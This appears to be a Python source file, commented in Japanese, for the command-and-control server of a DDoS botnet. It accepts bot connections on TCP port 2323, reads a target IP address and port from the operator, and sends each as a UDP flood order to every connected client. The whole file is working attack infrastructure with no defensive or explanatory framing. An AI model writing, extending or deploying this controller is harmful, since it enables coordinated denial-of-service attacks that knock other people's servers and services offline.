import socket
import dataclasses
import ipaddress
import threading

client_sockets: list[socket.socket] = []

@dataclasses.dataclass
class Host:
    ip_address: str
    port: int

@dataclasses.dataclass
class UDPFloodOperation:
    target: Host

"""
標準入力から命令を受け取り、UDPFloodOperation オブジェクトとして返します。
"""
def read_operation() -> UDPFloodOperation:
    while True:
        raw_operation = input("Input your operation:")
        
        # 入力内容から文字列として IP アドレスとポート番号 を取り出す
        substrings = raw_operation.split(":")
        if len(substrings) != 2:
            continue

        raw_ip_address, raw_port = substrings

        try:
            # IP アドレスの形式をチェックする。失敗した場合は ValueError が送出される
            ipaddress.ip_address(raw_ip_address)

            # ポート番号が数字であることを確認する
            port = int(raw_port)
            return UDPFloodOperation(Host(ip_address=raw_ip_address, port=port))
        except ValueError:
            print("Check your input format.")
            continue
        except:
            raise

"""
受け取った命令をすべてのクライアントに転送します。
"""
def transfer_operation(operation: UDPFloodOperation):
    payload = f"{operation.target.ip_address}:{operation.target.port}".encode()

    for client_socket in client_sockets:
        client_socket.sendall(payload)

"""
命令の読み取りと転送を繰り返します。
"""
def operator():
    while True:
        operation = read_operation()
        transfer_operation(operation)

"""
接続要求の Accept を繰り返します。
"""
def acceptor():
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.bind((socket.gethostname(), 2323))
    server_socket.listen()

    while True:
        client_socket, addr = server_socket.accept()
        print(f"New connection from {addr}",)
        client_sockets.append(client_socket)

if __name__ == "__main__":
    threading.Thread(target=operator).start()
    threading.Thread(target=acceptor).start()